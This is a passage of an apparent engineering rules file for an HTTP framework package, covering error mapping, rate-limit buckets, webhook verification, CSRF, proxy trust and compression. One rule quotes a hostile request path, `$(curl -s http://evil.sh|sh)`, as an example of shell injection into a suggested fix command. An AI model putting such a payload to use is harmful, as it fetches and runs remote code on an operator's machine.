  page would have given a 422 and a 403 the same identifier. `problemTypeFor(code)` answers
  `urn:ultimate:error:<CODE>`: per code, stable, and a URN has no host to rot. `finalize.ts`'s
  `lastResort` spells its one `type` as a literal because that function calls nothing, and
  `pipeline-finalize.test.ts` pins the literal against `problemTypeFor('X_INTERNAL')` so the two
  cannot drift. Never assert either value as a copied string — import the constant.

- **`error-map.ts` answers the status; `error-facts.ts` renders the throwable** (`As of
  2026-08-24`). One file did both and reached 501 lines, over the ceiling. The seam between
  them is `declaredStatusFor(code)` — `number | undefined`, exported to this package only —
  because the two questions are genuinely different: `statusFor` always answers a number, while
  "did ANYBODY classify this code" is what decides whether a 5xx may carry the throwable's own
  words back to the caller (`isUnclassifiedFailure`). Imports go one way, `error-facts.ts` →
  `error-map.ts`; a status read from the facts file would be the second table this package
  spent a release deleting.

- Statuses live in `error-map.ts` only. No other file writes a status number. The framework's
  table (`ERROR_STATUS`) is closed; an app declares its own codes' statuses with
  `registerErrorStatus()`, which refuses a code the framework already holds. Without that half,
  every app code was 500 and `pipeline.ts` paged the on-call for a wrong password. There is
  deliberately **no projection of the app's half**: `appErrorStatus()` was exported for "`x errors
  list` and the manifest" and neither ever called it (deleted 2026-08). It could not have worked —
  `APP_ERROR_STATUS` is process-global runtime state filled by the app's own imports, while both
  named surfaces are build artefacts derived from source, so in a CLI process it answers `{}`.
  Wiring one means deriving it from source, not re-exporting the map.

- **A handler's own `Response.status` is never rewritten.** `error-map.ts` answers the status of a
  THROW; a status a handler chose — `html(page, { status: 404 })`, which is what a page route's
  `withStatus(404, data)` in `@ultimat3/render` becomes — passes through every stage as written,
  body included, in dev and in production. `pipeline-handler-status.test.ts` pins it, because the
  render seam is only true while this is: ai-maxxing's `/fleet/nope` answered 200 for as long as
  the only way to a 404 was the error page, outside the app's shell.

- **The context carries the inbound headers, never the `Request`.** `ctx.requestHeaders` is set
  once at construction; `useRequestHeader` / `useRequestCookie` are what app code reads, and
  `UltimateRequest.cookie()` is what `hooks.authenticate` reads. A `Request` on the context is a
  second body reader past the size cap, the content-type parse and the cache.

- **`hooks.authenticate` has one declaration site: `configureAuthenticator()`.** A single value,
  not a list — two answers to "who is this?" is two identities per request. `@ultimat3/auth` is
  the same tier and can never import this package, so the app is what wires them together.

- **`hooks.devNotices` is dev-only, and the overlay path is the only place it is called.**
  `OverlayNotice` is declared structurally in `overlay.ts` because the packages that produce one
  — `@ultimat3/entity`'s N+1 codes, reported by `x dev` — are this tier or above and can never be
  imported here, exactly as `AuthzDecision` is. The call sits INSIDE the
  `config.dev && wantsOverlay` branch: the overlay is a notice's only surface, so a production
  process, or an agent that asked for problem+json, must not pay a diagnostic's per-request cost
  for findings nothing renders. No notices means no card, byte for byte.

- **`matchRoute` never throws — a pathname is whatever the client typed.** `decodeURIComponent`
  is called only through `router.ts`'s guarded `decodeSegment`, and a segment that will not decode
  answers `{ reason: 'path-invalid', segment }` → `X_PATH_INVALID` → 400. A bare `URIError` here
  reached `factsOf` as `X_INTERNAL`, so a `%ZZ` answered 500 and paged the on-call for a typo.
  Only the branch that would have decoded fails: static segments are compared raw, so a path that
  reaches no param or wildcard is still a 404 and precedence is unchanged.

- **`handle()` resolves to a Response or the server has no answer at all.** The request phases are
  guarded by `execute`'s own `try`; the two that run after them are guarded in `finalize.ts`, and
  neither guard is optional. A finalize stage that refuses the response it was handed degrades to
  `X_PIPELINE_FINALIZE_FAILED` (500), and the chain runs a **second** pass over that problem
  document — whose headers are writable — so the request id, CORS and the security headers still
  reach the client. Two passes, never a loop. A throw inside the recover stage (an app's `onError`,
  a `devNotices` producer) is answered with the problem document for the error the request actually
  hit: the stage that renders a throw has nothing left to render its own. Every degraded answer goes
  *through* the recover stage, never around it — reporting, logging and the overlay each keep one
  call site.

- **Both guards in that tail are TOTAL against a throwable that fights being read** (`As of
  2026-08`). `recoverWith`'s catch built its log line with `String(failure)`, which is itself a
  `TypeError` on a null-prototype object — thrown out of the one guard documented "never throws, by
  construction", from the frame with nothing above it. It is a log FIELD now, the same rule the
  `error-map` stage already follows, and `logger.emit` degrades a hostile field per key. The second
  half is `factsOf`: it read `record['code']` directly, and that read is a getter call or a
  `Proxy`'s `get` trap on a value the framework did not build — so a handler throwing one took the
  recover stage AND the `problem()` the guard degrades to, and `handle()` rejected. Every field
  comes off the throwable through core's `stringField`. Never spell either read inline again:
  `String(x)`, `${x}` and a bare property read on a caught value are all the same defect, and
  `error-render.ts` names seven prior instances.

- **A table keyed by a `code` is read with `Object.hasOwn`, never `[code] !== undefined`** (`As of
  2026-08`). `code` is a string off a throwable this package did not build, so `ERROR_STATUS` and
  `HTTP_ERROR_TITLES` — object literals, and therefore holders of every name on
  `Object.prototype` — answered `'toString'`, `'constructor'`, `'valueOf'` and `'hasOwnProperty'`
  with a FUNCTION. `statusFor` handed that to `new Response(body, { status })`, a `RangeError`
  raised inside `recoverWith`'s fallback, and `handle()` rejected: the same defect class as the
  reads above, arriving through a lookup instead of a property. `registerErrorStatus` had the third
  copy, refusing an app code named `toString` with a cause reading `the framework already maps it
  to function toString() { [native code] }`. `scripts/error-map.ts` reads this table correctly and
  always has. `APP_ERROR_STATUS` is a `Map`, which is why it never had the bug — prefer one for
  anything keyed by a value a caller chose.

- **`recoverWith`'s fallback is INSIDE its `try`.** `return problem(ctx.error, …)` sat beside the
  guard, so the file whose one promise is "never throws, by construction" rested on every reader
  below that line being total. The degraded answer is a literal `problem+json` document naming
  `X_INTERNAL`, built with no call that could fail in turn, and the renderer's own failure goes to
  the log as `pipeline.problem_failed` — a last resort sharing a code path with what just broke is
  not one.

- **One request spends a LIST of rate-limit keys, and the tenant's is the second** (`As of
  2026-08-24`). `rateLimitKey` picked ONE subject — actor > org > ip, exclusive — and `actorView`
  answers `null` for anonymous, so `orgId` was consulted only for a caller with an org and no id:
  **no authenticated request ever touched an org bucket**. A tenant with 8,000 seats whose
  integration entered a retry loop therefore took 8,000 × the per-actor burst against one shared
  pool, every bucket inside its own limit, and no number an operator could set would have refused
  it — while `@ultimat3/jobs` has had `perTenant` since it shipped. `rateLimitSpends` answers the
  caller's key **and** `tenant|org:<id>` when the app declared `rateLimit.tenantBucket`; the stage
  spends them in order and stops at the first refusal, so a caller its own bucket already refused
  costs its tenant nothing. The tenant key is deliberately NOT scoped to the route — a per-route
  tenant bucket is the same number multiplied by the route table, which is not a cap. `null` is
  the default because one tenant is a person and the next is five thousand seats (axiom 8), and a
  name nothing declares is `X_RATE_LIMIT_TENANT_BUCKET_UNKNOWN` at `defineHttpConfig`, never a
  silent fall-through to `default`. The headers report the bucket **closest to refusing**: telling
  a client `remaining: 99` off its own bucket while its tenant's holds 2 is a number that plans a
  caller into a 429.

- **The memory rate-limit store is bounded, and the eviction order is part of the guarantee.**
  The key falls back to the connection address (`rateLimitSpends`), so a scan rotating through an
  IPv6 /64 mints one entry per request — an unbounded map hands the flood the process. Every
  entry carries `forgetAtMs`, the instant a refilled bucket becomes indistinguishable from a
  missing one, and the sweep drops those for free. `DEFAULT_MAX_RATE_LIMIT_KEYS` is the backstop,
  and it evicts the entries **closest to full** first: throwing away a spent bucket is a free
  reset for whoever spent it, so the most-throttled key is the last one to go. Never swap that
  comparator for insertion order or an LRU — recency is not the same as worthlessness here.

- **The limiter takes a `Clock`; `Date.now()` is not read here** (`As of 2026-08-19`). `rate-limit.ts`
  read it inline while BOTH production call sites (`server.ts`, `pipeline.ts`) built their limiter
  with no override, so the bucket maths that decides whether a caller is throttled could not be
  frozen by any test — while `@ultimat3/auth`'s credential limiter has taken an injected `Clock`
  since it shipped. `createRateLimiter({ clock })` defaults to `systemClock`, the same shape as
  `createRequestContext`'s `init.clock`. Deliberately NOT a `clock` on `PipelineDeps`:
  `deps.limiter` is already the one seam for handing the pipeline a limiter you built, and a second
  entry point for one number is axiom 1.

- **Where the limiter's counters live is DECLARED by the app, never inferred, and refused at
  boot — and there is no default.** `DEFAULT_RATE_LIMIT` carries no `scope`, so
  `resolveRateLimitConfig` refuses `X_RATE_LIMIT_SCOPE_UNSET` at `defineHttpConfig` when a limiter
  that is ENABLED has not been told. `'process'` used to be the default, which made "nobody asked"
  and "the app said one replica" the same value while `docker/helm/values.yaml` runs three — so
  `assertRateLimitScope` below, which only fires on a `'shared'` declaration, could never see the
  silent case. A disabled limiter owes no declaration: nothing is enforced, so nothing can be
  wrong. The rest of the check is unchanged: `RateLimitStore.scope` says what a driver provides; `config.rateLimit.scope` says what
  the deployment requires; `assertRateLimitScope` compares them once, inside `createPipeline` —
  the one construction path `createServer`, the tests and any embedder all share. `'shared'` over
  a per-process store is `X_RATE_LIMIT_NOT_SHARED` before the socket opens, because the failure it
  replaces is silent: the limiter's counters are **per process**, and `docker/helm/values.yaml`
  runs `roles.web.replicas: 3` before its HPA has said anything, so every configured bucket was
  being enforced three times over with a green `x verify`. Nothing here reads the
  environment to guess a replica count — an app that scales is the only thing that knows. The
  supported way to install one is `createServer({ rateLimitStore })`, which builds the limiter
  through `createRateLimiter` and hands it to the `PipelineDeps.limiter` seam that already
  existed; never add a second limiter entry point beside it.

- **The shared store is `postgresRateLimitStore({ executor })`, and it is what makes
  `scope: 'shared'` satisfiable** (`As of 2026-08`). Before it, `assertRateLimitScope` refused
  every store the framework shipped, so the declaration required by a chart with `replicas: 3` had no
  answer. `PgExecutor` is declared STRUCTURALLY here, exactly as `@ultimat3/action`'s idempotency
  store declares it: this package has no `@ultimat3/db` dependency, and taking one to type a single
  method would put the database package in http's install graph. The refill expression is repeated
  four times inside `on conflict do update` **on purpose** — only a direct `x_rate_limit.<column>`
  reference reads the row as it is after the lock, so a CTE computing it once would compute from
  the statement's own snapshot and lose a concurrent spend. `spent` is a stored column because the
  token count alone cannot tell a take that landed at 0.5 from a refusal with 0.5 left, and the
  invented answer would be "allowed". `purgeExpired(nowMs)` takes the CALLER's clock and never
  `now()`: `last_ms` is written from the caller's, so measuring against the server's reads the
  offset between the two as refill and deletes buckets a throttled caller is still sitting in.

- **A bucket a route names is a bucket something must register.** `meta.rateLimit` selects by
  name and `meta.rateLimitBucket` carries the numbers; `withRouteBuckets` (`rate-limit-buckets.ts`)
  merges them into `config.rateLimit.buckets` at construction, in `createServer` and again in
  `createPipeline` — idempotently, since the store-backed limiter is built from the merged config
  and `bucketFor` must see the same table the pipeline does. It has to happen there: routes do not
  exist when `defineHttpConfig` builds the table, so a name declared and never registered fell
  through to `default` — an action declaring `limit: 5` ran on 120 burst while its OpenAPI
  operation published 5. **Precedence is refusal, not a winner.** An identical restatement passes;
  any disagreement, with the config or with another route, is `X_RATE_LIMIT_BUCKET_CONFLICT` before
  the socket opens — the same shape as `assertRateLimitScope` and as `@ultimat3/auth`'s
  `AuthLimiter` policy check, and for the same reason: the declaration that lost would go on being
  read as enforced. Never make one side the default winner.

- **Registering into the config is only half of it — the installed LIMITER must hold the bucket
  too.** `createRateLimiter` closes over its config, so a limiter handed to `PipelineDeps.limiter`
  resolves names against the table it was built with; one built before the routes existed misses
  the route's name, falls through `bucketFor` to `default`, and was measured at 120 burst and 21
  of 21 requests allowed for a route declaring 5. `RateLimiter.buckets` publishes that table —
  declared, never inferred, exactly as `RateLimitStore.scope` is — and `assertRouteBuckets` runs
  beside `assertRateLimitScope` in `createPipeline`. **Refused, never rebound**: a `RateLimiter`
  is opaque, so rebinding means discarding the caller's limiter and the store it carries, and a
  caller who built their own may have meant their own numbers. A limiter that declares no table
  is refused too — what cannot be shown to hold is not assumed to hold.

- **`verifyWebhookSignature` is a FUNCTION, never a pipeline stage** (`As of 2026-08-24`). The
  secret is per SENDER, and only the route knows which sender it is serving; a stage would need one
  secret for the whole app or a table this package has no business holding. It reads the body
  through core's `readWithinLimit` — the same counting reader `UltimateRequest.#read` uses — so it
  composes with the cap rather than defeating it, and it answers the raw text so the caller parses
  the bytes that were signed rather than a re-serialisation of them.

  The order inside it is load-bearing: the mac is checked BEFORE the freshness window, so
  `X_WEBHOOK_SIGNATURE_STALE` means *authentic and old* and never *unreadable and old* — an
  operator reading it goes to a clock or a replay, which is the only reason the second code exists.
  The window is `Math.abs`, both directions: a sender whose clock runs ahead is the same replay
  window pointed the other way, and accepting the future half doubles it. The timestamp is parsed
  digits-only because `Number('nope')` is `NaN` and `NaN > toleranceMs` is FALSE — the one guard
  whose failure mode is "the check does not run". `:` is refused in the id and the topic because
  one mac over `v1:t:evt:01HZ:orders.paid:<body>` would otherwise authenticate two different
  id/topic splits. The comparison is `timingSafeEqual` and may never become `===`; `bun run
  secret-compare` is the mechanical half and `mac`/`signature` are names it reads.

  **The FORMAT is `@ultimat3/core`'s and is not re-declared here** (`As of 2026-08-24`).
  `packages/core/src/webhook-signature.ts` owns the canonical string, the mac and the parse;
  this file owns the POLICY — what counts as fresh, how large a body may be, and which refusal a
  receiver answers with. It shipped for one release as two implementations, here and in
  `@ultimat3/jobs`, held together by a hex literal asserted in two test files: this package is
  tier 2 and may not reach tier 3, that one's boundary forbids `http`, so the one copy lives at
  the tier both can reach — the argument `timing-safe-equal.ts` makes for itself. The two literal
  vectors stay until `scripts/webhook-round-trip.test.ts` replaces them. **Never re-declare the
  canonical string here.**

- No `any`. Validation goes through Standard Schema (`validate.ts`), not a vendor API.

- Health endpoints answer outside the pipeline, on purpose.

- **Lifecycle belongs to core.** `server.ts` uses `beginWork()`, `markReady()`,
  `drain()` and `healthzPayload()`/`readyzPayload()`. Never keep a private `state` or
  in-flight counter — core waits on work it does not know about, so a private counter
  hangs every deploy at the `inflight` phase.

- **`stop()` hands its two hooks back ABOVE its early return** (`As of 2026-09`). The `close` hook
  sets `server = undefined`, so on the SIGTERM path `if (server === undefined) return` skipped the
  `unregister?.()` pair in the `finally` — for exactly the path production takes. Every later
  `stop()` (a test teardown, `x dev`'s role rollback) left both registrations pointing at a socket
  that was already gone, and `shutdownHookCount()` — the probe `packages/core/CLAUDE.md` names for
  this leak — climbed by two per server per lifecycle. `packages/http/e2e/server.e2e.test.ts` reads
  that probe now; the shape is `@ultimat3/jobs`' worker teardown, where the release is the
  closure's business and never the drain's.

- **A pathname reaching a `fix:` goes through `renderFixShellArg`** (`As of 2026-09`).
  `routeNotFound`'s fix is `x g route <path>`, a command, and the path is whatever an anonymous
  caller typed: `GET /$(curl -s http://evil.sh|sh)` rendered that substitution verbatim into the
  line the framework tells its reader to paste. The value still travels in the `cause`, which is
  read rather than run. `renderFixLiteral` does not cover this — its double quotes leave `$(…)`
  live in every POSIX shell.
  **A `code` is gated instead of screened** (`As of 2026-09-06`): `factsOf`'s fallback `fix:` is
  `x errors explain <code> --json`, and `code` is a string field off a throwable this package did
  not build — a worker message, a WebSocket frame, an app's own object — so it goes through core's
  `FRAMEWORK_CODE`, never `startsWith('X_')`. A value that is not a code answers nothing anyway,
  so the honest command is `x errors list --json`. Same gate, same reason, as `@ultimat3/mcp`'s
  `server.ts`; the value still travels in `facts.code`.
  **And a SUPPLIED `fix:` is taken only from a BRANDED framework error** (`As of 2026-09-06`). The
  gate above screens the code this package renders INTO a command; this one screens a whole command
  a throwable handed over. `factsOf` normalises a worker message, a WebSocket frame and any app
  object, so a foreign `fix` is remote text landing in the line an operator is told to paste, and a
  framework code beside it makes the line read as the framework's own — `isUltimateError`, and
  nothing else, is what says the value went through `renderFixShellArg` and this tree's gate. An
  error that crossed a wire and lost its brand falls to the generated line, which is honest. The
  `cause` still travels: a cause is read, never run.

- **Borrowed error codes are never titled or registered here.** `X_FORBIDDEN` is policy's,
  `X_UNAUTHENTICATED` is auth's; both sit in `HTTP_BORROWED_ERROR_CODES`, which carries codes
  only. `HTTP_ERROR_TITLES` holds owned codes, and `registerErrorCodes` takes it whole and
  unguarded — declaring a borrowed one throws `X_ERROR_CODE_DUPLICATE` at import, which is the
  point. `factsOf` therefore reads a borrowed code's title off the error itself, never the map.

- **A `cache-control` age is delta-seconds or it is DROPPED, never emitted** (`As of 2026-08-26`).
  `finiteDeltaSeconds` in `response.ts` — `Number.isSafeInteger && >= 0`, per field. `max-age=NaN`
  is not a shorter age, it is an unparseable directive a conforming cache IGNORES, so the response
  fell back to heuristic caching rather than to the declared age. TOTAL, never a throw: this is the
  response path, and a bad cache hint must not become a 500. Every fallback is the SHORTER
  direction — `max-age` to 0, `s-maxage` and `stale-while-revalidate` omitted — so nothing here can
  lengthen an age the caller did not ask for. `http.cache_hint_not_delta_seconds` names the field.
  **The boot-time half is `route-cache.ts`, `As of 2026-08-26`** — the layered form: refuse where
  the value is WRITTEN, be total where it is USED. `createRouter` screens `Route.cache`'s three
  delta-seconds fields per route and throws `X_CONFIG_INVALID` naming the route and the key, so
  `cache: { maxAgeSeconds: Number(process.env.CACHE_AGE) }` fails at boot instead of registering
  cleanly and surfacing as one warn line per request, forever. The two screens must accept exactly
  the same set: this one decides what may be DECLARED, `finiteDeltaSeconds` what may be WRITTEN,
  and a value one accepts and the other drops is a silent hole between them. **Zero stays legal at
  both ends** — `max-age=0` is "revalidate every time" and `PRIVATE_CACHE`, `defaultCache`'s
  anonymous hint and the CLI's authorized-object hint all declare it. `ctx.cache` is NOT screened
  and must not be: it is app-set per request at runtime, which is the total side by definition.

- **`ServerOptions.drain` is `app.config.ts`'s `drain` section, `As of 2026-09-23`.** Its
  `readinessGraceMs` goes to core's `configureLifecycle` exactly as `drainTimeoutMs` does — only
  when declared, so an app's own `configureLifecycle({ readinessGraceMs })` is not reverted by boot.
  Core waits it out between the `/readyz` flip and this package's `accept` hook
  (`server?.stop(false)`), so endpoints stop routing here before the socket closes. It is the one
  reader `config-readers` sees for `drain.readinessGraceMs`; a boot that never passes it runs on
  core's environment default (5000 ms, 0 in development/test).

- **A 5xx cause is withheld unless its code opts in, `As of 2026-09-23`** (`hasPublicCause` in
  `problem-meta.ts`). The old rule blanked only an UNDECLARED 5xx, and `X_DB_STATEMENT_FAILED`'s
  status row made it declared — so production 500 bodies carried the Postgres message and the SQL.
  The framework's four opt-ins are refusals whose cause is the instruction; an app opts its own in
  with `registerProblemMeta({ CODE: { publicCause: true } })`. `dev: true` shows everything.

- **The security headers are built once per `(SecurityConfig, https)`** (`responseSecurityHeaders`,
  a `WeakMap`). Measured: 30.3 µs a call rebuilding the CSP and re-hashing `OVERLAY_STYLE`, 0.03 µs
  memoised. A config is never mutated after `defineHttpConfig`; a test that needs other headers
  builds another config object.

- Tests must not touch the network — the preload seals `fetch`. Socket tests live in
  `e2e/` and run with `bun test ./packages/http/e2e/`, sealed: `start()` calls core's
  `markListening()`, so the seal treats our own port as self, not egress. Never unseal.

## 2026-10-02 — plan 101 slice 04: what the edge stopped assuming

A dated record; the rules above this heading describe the package as it was before it.

| Was | Now | Why |
|---|---|---|
| anonymous callers exempt from `csrf` | an anonymous unsafe request carrying `Origin` or `sec-fetch-site` is judged like a signed-in one; exempt are an `Authorization` header and an anonymous request with neither header | login CSRF: a hostile page submits the sign-in form with the attacker's credentials. The no-evidence exemption stays because an inbound webhook and an RFC 8058 one-click unsubscribe are header-less anonymous POSTs — removing it failed 17 `@ultimat3/action` tests |
| `x-forwarded-client-cert` read whenever `trustProxy` was set | read only with `trustClientCertHeader: true` | `trustProxy` says the proxy appends to `x-forwarded-for`, not that it strips a certificate header the client sent — and this header names an identity |
| a failed `auth: 'required'` never metered | the `auth` stage spends `rateLimit.defaultBucket` under `unauthenticated\|ip:<address>` | the 401 leaves before `rate-limit`, so credential guessing — the bearer mount's included — was unbounded |
| `/healthz`, `/readyz` answered the whole `HealthReport` to anyone | `{ state, ready, role }`, the rest for a `healthDetailPeers` peer | both answer outside the pipeline; the build id, the in-flight count and the dependency names were a stranger's to read |
| a hidden 5xx kept its authored `fix:` | `callerFix`, else `x errors explain <CODE> --json` | the fix is written from the same statement, row or path the withheld cause was |
| `public` / `s-maxage` were the only shared-cache offers | any `max-age`, `must-revalidate` or `proxy-revalidate` without `private`/`no-store` is one | RFC 9111 §3 lets a shared cache store on explicit freshness alone |
| context headers merged with `headers.set` | `Set-Cookie` is appended | it is the one header that is a list of lines; only the last cookie survived |
| a timed-out handler left the in-flight count with its response | held (`beginWork()`) until it settles | a drain closed the pool under work still running |
| `requestTimeoutMs` up to `MAX_SAFE_INTEGER` | capped at 2^31−1 ms; a larger `x-request-timeout-ms` is ignored | a longer timer arms ~1 ms: every request answered `X_TIMEOUT` |
| the default-locale redirect copied the path remainder | through `normalizePath` | `//host/x` after the prefix was a scheme-relative `Location` |
| `locationFor` handed any other-origin target to the router | `http:`/`https:` only, else the requested path; `@ultimat3/render`'s `responseVerdict` holds the same rule | the router assigns the value to `window.location` |
| a body with no `content-type` parsed as "no body" | `X_BODY_INVALID` | an all-optional schema validated a request nobody read |
| `X_CSRF_BLOCKED` titled "a credentialed write arrived from an origin that is not allowed to make it" | "an unsafe request that did not prove same-origin" | the code and its status are unchanged; the title no longer says "credentialed", which stopped being the condition |

## Moved out 2026-11-02 (plan 101 wave 1, the `CLAUDE.md` ceiling)

Verbatim from [`packages/http/CLAUDE.md`](../../packages/http/CLAUDE.md), which keeps the rule in one line.

### Rules — the context

- **`bearerMount` re-serves existing `Route`s, never re-projects them** (`bearer-mount.ts`): same
  handler, policy, idempotency; adds the credential (bearer only, `WWW-Authenticate` on 401), the
  cut (outside the token's scopes = `X_ROUTE_NOT_FOUND`, the MCP rule), and a per-token bucket
  keyed by a SHA-256 of the token. Bad prefix / unknown name / double claim:
  `X_BEARER_MOUNT_INVALID` at construction. **The cut is decided in the `auth` stage** — one
  authenticator per route, closed over its scope — so an out-of-scope token is 404 before `body`
  (422) and `authz` (403) could describe the primitive. **The prefix is opaque**: `<prefix>/*rest`
  for every method (`opaquePrefix`) answers no token / a bad token with the same 401 challenge a
  served path gives, and a valid token with the same 404 — never 404-vs-401 or a 405 naming methods.
  That 404 SPENDS the token's allowance (once; a served call is charged in the handler), so a
  token cannot walk the cut for free.

### Rules — the pipeline

- **Every proxy-supplied header goes through `forwardedElement(header, hops)`** — the entry at
  `entries.length - hops`, never `[0]`; a short chain trusts nothing. **Except `x-forwarded-proto`**
  (`forwardedProto`): proxies usually OVERWRITE it, so a list shorter than `hops` reads its first
  entry (an overwrite erased the client's value; what is left a trusted hop wrote) — HSTS behind
  two hops. A full-length list is read like an address. `trustProxy` defaults to false
  and requires `trustedProxyHops`. `x-forwarded-proto` (HSTS) and Envoy XFCC (`peer-identity.ts`) ride
  it; `ctx.peer` is `null` unless trusted AND `trustClientCertHeader` is declared (appending to
  XFF is no promise of stripping a client-sent cert header), and is never an actor.

## Moved out 2026-11-03 (plan 101 wave 2, the `CLAUDE.md` ceiling)

Verbatim from [`packages/http/CLAUDE.md`](../../packages/http/CLAUDE.md), which keeps each rule's first sentence and points here.

### Rules — configuration

- **Every numeric knob `defineHttpConfig` resolves is screened** (`port`, `bodyLimitBytes`,
  `requestTimeoutMs`, `maxInflight`, `trustedProxyHops`) → `X_CONFIG_INVALID`
  (borrowed). `requestTimeoutMs` tops out at `MAX_TIMER_MS` (2^31−1): past it a timer arms ~1 ms.
  `buildId: null` is a declaration (`=== undefined`, never `??`); `hostname` never reads `HOSTNAME`. Helpers carry `Finite` (`assertFiniteCount`, `assertFiniteKeyCap`,
  `assertFiniteBodyLimit`) so `bun run finite-bounds` sees them; `webhook-verify.ts` and
  `rate-limit.ts` screen their own. **The floor is per option**: `requestTimeoutMs: 0` and
  `maxInflight: 0` are "off"; `trustedProxyHops` floors at 1. `resolveTrustedProxyHops` owns both
  refusals (`X_TRUST_PROXY_UNSET`, `X_CONFIG_INVALID`), with no `?? 0` behind it.


### Rules — errors and the problem document

- **A browser failing `auth: 'required'` is redirected; an agent gets the problem document**
  (`auth-redirect.ts`, in `error-map` before the overlay). `config.signInPath` is `null` until named.
  `nextAfterSignIn` is the ONE `?next=` reader: same-origin paths only, decoded ONCE (by the
  caller's parser, never again here — `%26` stays `%26`), any C0/DEL refused, non-ASCII
  percent-encoded for `Location`, re-parsed against an unreachable origin, never throws. It
  returns the RESOLVED path (never the raw string) and refuses one starting `//`; `locationFor`
  never emits a same-origin pathname starting `//` (`/.//…` instead).


### Rules — the context

- **A shared document renders in `withAnonymousRequest(ctx, url, fn)`** (`context.ts`): `withChildContext`'s
  rebuilt services under the request's own fields (a service never shadows one), the anonymous actor,
  the caller's narrowed `url`, the default zone, NO inbound headers (an empty set, never a deny-list),
  `ip`/`peer`/`clientBuildId`/`authz`/`rateLimit`/`readBody` empty. A new visitor-derived slot on
  `RequestContext` is cleared there. Not a bare `withChildContext`, where `setRedirect` is `X_NO_REQUEST`;
  not a spread of `ctx`, whose services know the visitor. The redirect slot is `scope`'s.


### Rules — the pipeline

- **One deadline per request** (`deadline.ts`): `requestTimeoutMs` (30 s, `0` off; Bun's
  `idleTimeout` derives from it, `idle-timeout.ts`), shortened by `x-request-timeout-ms`, never
  lengthened. `ctx.signal` is the deadline OR the caller going away (`Request.signal`'s abort
  forwarded into the one controller); `expired` is the timer's alone. To headers only; the 504 is
  final (race winner only); a hang-up is `X_ABORTED` (499). `deadlineAt` is published as core's
  `ctx.deadlineAt` (`traceHeaders()` sends it on). `deadline.clear()` in the `finally`. **A handler
  outliving its 504 is held in core's in-flight count** (`beginWork()`, `pipeline-inflight.test.ts`).


### Rules — rate limiting

- **A failed `auth: 'required'` is metered in the `auth` stage** (`spendUnauthenticated`,
  `rate-limit-stage.ts`): `defaultBucket` under `unauthenticated|ip:<address>`, not route-scoped,
  spent only on failure — the 401 leaves before `rate-limit`. Covers the bearer mount's bad tokens.
  Spent, it REFUSES the address before `authenticate()` (`refuseExhaustedAddress`, via the store's
  read-only `peek` — never a take: that was an upsert per signed-in page),
  a valid credential included; no `ctx.ip`, no gate. Signed-in callers behind that NAT wait too.

## The shared rate-limit store's own deadline (2026-11-06)

Before: `postgresRateLimitStore`'s `take`/`peek` waited as long as the pool did. Under
`x drill pg-blackhole` on `examples/dummy` a POST spent ~16 s in the limiter (the `web` role's
10 s statement bound + `UNANSWERED_GRACE_MS` + one sweep tick) before `rate-limit-degrade.ts`
switched it to memory, then its own statement waited a second bound: slowest request 21.0 s
against a 20 s drill budget, past 30 s at the default deadline. Now each round trip races
`RATE_LIMIT_STORE_DEADLINE_MS` (250, `rate-limit-store-deadline.ts`) and a miss is
`X_RATE_LIMIT_STORE_TIMEOUT`, one of the codes `isRateLimitStoreUnreachable` degrades on — so the
degraded path is the one that already existed (`http.rate_limit.degraded`, per-pod memory), reached
in a quarter second. Same drill after: slowest 16.1 s, twice. Not a server-side
`SET LOCAL statement_timeout`: the server's bound cannot fire when the path is gone, and a pin's
sweep deadline is its bound + 5 s. The abandoned statement is not cancelled (`PgExecutor` has no
seam); the pool's sweep still retires it. The number, measured on loopback (cold connect 15–31 ms,
100 concurrent takes on one key ≤ 11.3 ms), is in the constant's comment; `deadlineMs` overrides it.
Cost, stated: a pool saturated past 250 ms by the app's own work also degrades the limiter to per
pod for those decisions — logged, and a weaker limit rather than none. Proof:
`rate-limit-store-deadline.test.ts`, `packages/testing/src/rate-limit-store-blackhole.live.test.ts`.

## No drain deadline

`drain.deadlineMs` is the one drain budget (core, per role). The key `drainTimeoutMs` (deleted in
25.0.0) is `X_CONFIG_INVALID` via `refuseDeletedHttpKeys`. `ServerOptions.drain` passes only
`readinessGraceMs`, and only when declared.

## `compress`, in full (moved 2026-11-12, sweep 11)

- **`compress` is the last stage and has no option** (`compress.ts`, `compress-read.ts`): `zstd` then `gzip` by RFC 9110 weight; a 304's validator form is its 200's (`etag-form.ts`); a public strong-ETag body is coded once per process (`compress-cache.ts`, LRU 512 / 16 MiB). Signed-in: coded only when `immutable`. ≤256 KiB declared is coded whole; past it, or undeclared once 1 KiB is read, streamed with no length. An undeclared NDJSON feed never is. A refused response is the SAME object. `private`, `no-store`, `no-cache` or `no-transform` is identity (BREACH); `vary: accept-encoding` goes on every answer past the type and cache conditions. A counted read that overruns, fails or passes `ctx.signal`, or a `gzipSync` throw, logs `http.compress_failed`: identity, whole. An `immutable` asset is coded ONCE in the background at br 11 / zstd 19 / gzip 9 (`compress-precode.ts`, 2 keys at a time; a coder that throws is logged, never unhandled), and later hits are lookups (moved here 2026-11-19).

## `bearerMount`, in full (moved 2026-12-02)

- **`bearerMount` re-serves existing `Route`s, never re-projects them** (`bearer-mount.ts`): the cut is decided in the `auth` stage (outside it: `X_ROUTE_NOT_FOUND`); the token allowance is spent once, in the authenticator; a declared `rateLimit` REPLACES `default`, a route's own and the tenant allowance stay; a successor `Link` is rewritten or removed (`bearer-mount-wire.test.ts`). ‡
